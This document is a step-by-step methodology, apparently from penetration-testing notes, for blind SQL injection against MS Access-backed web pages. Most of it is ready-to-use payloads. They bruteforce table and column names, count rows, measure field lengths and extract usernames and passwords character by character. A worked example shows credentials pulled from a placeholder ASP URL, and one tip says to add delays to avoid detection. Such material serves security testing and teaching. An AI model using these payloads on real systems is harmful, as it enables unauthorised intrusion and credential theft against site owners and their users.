# MS Access Blind SQL Injection Methodology

This document outlines the step-by-step methodology for exploiting blind SQL injection vulnerabilities in MS Access databases.

## Overview

Blind SQL injection in MS Access is challenging because:
- No SLEEP/BENCHMARK functions
- No stacked queries
- Limited error messages
- Must rely on response differences

## Step-by-Step Methodology

### Step 1: Bruteforce Table Name

**Goal**: Identify valid table names in the database.

**Technique**: Use UNION SELECT with table name list.

**Query Pattern**:
```sql
' AND (SELECT TOP 1 1 FROM TableNameToBruteforce[i])%00
```

**Detection**: 
- If table exists: Same HTML page layout (query succeeds)
- If table doesn't exist: Error message or different layout

**Example**:
```sql
' AND (SELECT TOP 1 1 FROM users)%00
' AND (SELECT TOP 1 1 FROM admin)%00
' AND (SELECT TOP 1 1 FROM accounts)%00
```

### Step 2: Bruteforce Field Name

**Goal**: Identify valid field/column names in the discovered table.

**Technique**: Use UNION SELECT with field name list.

**Query Pattern**:
```sql
' AND (SELECT TOP 1 FieldNameToBruteForce[j] FROM table)%00
```

**Detection**:
- If field exists: Same HTML page layout
- If field doesn't exist: Error message

**Example**:
```sql
' AND (SELECT TOP 1 username FROM users)%00
' AND (SELECT TOP 1 password FROM users)%00
' AND (SELECT TOP 1 id FROM users)%00
```

### Step 3: Bruteforce Table Row Count

**Goal**: Determine the number of rows in the target table.

**Technique**: Use IIF with COUNT function.

**Query Pattern**:
```sql
' AND IIF((SELECT COUNT(*) FROM validTableName) = X, 1, 0)%00
```

**Process**:
1. Start with X = 0
2. Increment X until query returns 1 (true)
3. When X matches row count, page layout matches baseline

**Example**:
```sql
' AND IIF((SELECT COUNT(*) FROM users) = 0, 1, 0)%00
' AND IIF((SELECT COUNT(*) FROM users) = 1, 1, 0)%00
' AND IIF((SELECT COUNT(*) FROM users) = 10, 1, 0)%00
```

### Step 4: Bruteforce Field Value Length

**Goal**: Determine the length of field values.

#### For Row 1:

**Query Pattern**:
```sql
' AND IIF((SELECT TOP 1 LEN(ATTRIB) FROM validTableName) = X, 1, 0)%00
```

**Example**:
```sql
' AND IIF((SELECT TOP 1 LEN(username) FROM users) = 5, 1, 0)%00
' AND IIF((SELECT TOP 1 LEN(password) FROM users) = 32, 1, 0)%00
```

#### For Row N (where N > 1):

**Query Pattern**:
```sql
' AND IIF((SELECT TOP N LEN(ATTRIB) FROM validTableName WHERE KEY_FIELD<>'value1' AND KEY_FIELD<>'value2'...) = X, 1, 0)%00
```

**Important**: Must exclude previously discovered values using WHERE clause.

**Example** (for row 2, assuming 'id' is key field):
```sql
' AND IIF((SELECT TOP 2 LEN(username) FROM users WHERE id<>'1') = 6, 1, 0)%00
```

**Example** (for row 3):
```sql
' AND IIF((SELECT TOP 3 LEN(username) FROM users WHERE id<>'1' AND id<>'2') = 4, 1, 0)%00
```

### Step 5: Bruteforce Table Content (Character-by-Character)

**Goal**: Extract actual field values character by character.

**Query Pattern**:
```sql
' AND IIF((SELECT TOP N MID(ATTRIBxxx, POS, 1) FROM validTableName WHERE KEY_FIELD<>'value1' AND KEY_FIELD<>'value2'...) = CHAR(ASCII), 1, 0)%00
```

**Parameters**:
- **N**: Row number to extract
- **POS**: Character position (1, 2, 3, ...)
- **ATTRIBxxx**: Field name to extract
- **KEY_FIELD**: Primary key or unique field
- **ASCII**: ASCII value to test (0-255, typically 32-126 for printable)

**Process**:
1. For each row (N = 1, 2, 3, ...)
2. For each character position (POS = 1, 2, 3, ... up to LEN)
3. For each ASCII value (32-126 for printable characters)
4. Test if MID(ATTRIB, POS, 1) = CHAR(ASCII)
5. When match found, record character and move to next position

**Example** (extract first character of username in row 1):
```sql
' AND IIF((SELECT TOP 1 MID(username, 1, 1) FROM users) = CHAR(65), 1, 0)%00  -- Test 'A'
' AND IIF((SELECT TOP 1 MID(username, 1, 1) FROM users) = CHAR(66), 1, 0)%00  -- Test 'B'
' AND IIF((SELECT TOP 1 MID(username, 1, 1) FROM users) = CHAR(97), 1, 0)%00  -- Test 'a'
```

**Example** (extract second character of password in row 2, assuming 'id' is key):
```sql
' AND IIF((SELECT TOP 2 MID(password, 2, 1) FROM users WHERE id<>'1') = CHAR(50), 1, 0)%00
```

## Complete Example Workflow

### Scenario
- Target: `http://example.com/page.asp?id=1`
- Vulnerable parameter: `id`
- Goal: Extract usernames and passwords from `users` table

### Step 1: Confirm Table Exists
```sql
http://example.com/page.asp?id=1' AND (SELECT TOP 1 1 FROM users)%00
```
**Result**: Page loads normally → table exists

### Step 2: Find Fields
```sql
http://example.com/page.asp?id=1' AND (SELECT TOP 1 username FROM users)%00
http://example.com/page.asp?id=1' AND (SELECT TOP 1 password FROM users)%00
http://example.com/page.asp?id=1' AND (SELECT TOP 1 id FROM users)%00
```
**Result**: All load normally → fields exist

### Step 3: Count Rows
```sql
http://example.com/page.asp?id=1' AND IIF((SELECT COUNT(*) FROM users) = 3, 1, 0)%00
```
**Result**: Page loads normally → 3 rows exist

### Step 4: Get Lengths (Row 1)
```sql
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 LEN(username) FROM users) = 5, 1, 0)%00
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 LEN(password) FROM users) = 32, 1, 0)%00
```
**Result**: Username length = 5, Password length = 32

### Step 5: Extract Content (Row 1, Username)
```sql
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 MID(username, 1, 1) FROM users) = CHAR(97), 1, 0)%00  -- 'a'
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 MID(username, 2, 1) FROM users) = CHAR(100), 1, 0)%00  -- 'd'
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 MID(username, 3, 1) FROM users) = CHAR(109), 1, 0)%00  -- 'm'
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 MID(username, 4, 1) FROM users) = CHAR(105), 1, 0)%00  -- 'i'
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 1 MID(username, 5, 1) FROM users) = CHAR(110), 1, 0)%00  -- 'n'
```
**Result**: Username = "admin"

### Step 6: Extract Content (Row 2, Username)
```sql
http://example.com/page.asp?id=1' AND IIF((SELECT TOP 2 MID(username, 1, 1) FROM users WHERE id<>'1') = CHAR(117), 1, 0)%00  -- 'u'
```
**Note**: Must exclude row 1 using `WHERE id<>'1'`

## Automation Tips

1. **Baseline Response**: Always establish baseline (normal page) first
2. **Response Comparison**: Compare response length, status code, or content
3. **Binary Search**: For numeric values (counts, lengths), use binary search
4. **Character Set**: Focus on printable ASCII (32-126) first
5. **Error Handling**: Distinguish between "table doesn't exist" and "field doesn't exist"
6. **Rate Limiting**: Add delays between requests to avoid detection

## Limitations

- **No Time-Based**: Cannot use SLEEP/BENCHMARK
- **Heavy Queries**: Can use computationally expensive queries for time inference (not reliable)
- **Response-Based Only**: Must rely on response differences
- **Slow Process**: Character-by-character extraction is very slow

## Tools

**⚠️ Our Testing Approach:**
- **Manual curl commands**: Individual, controlled requests with handcrafted payloads
- **Manual response analysis**: Review each response file manually
- **Python scripts with requests**: Making individual HTTP requests (manual testing)
- **No automated scanners**: SQLMap, Burp Intruder, and similar tools are NOT used

**Reference Tools (NOT used in our testing):**
- Burp Suite Intruder: Automated payload generation - **NOT USED**
- SQLMap: Automated SQL injection tool (limited MS Access support) - **NOT USED**
- Custom bruteforcing tools: Automated enumeration - **NOT USED**

## References

- OWASP Testing Guide - MS Access
- MS Access SQL Injection Cheat Sheet
- Brett Moore - Access SQL Injection (2003)

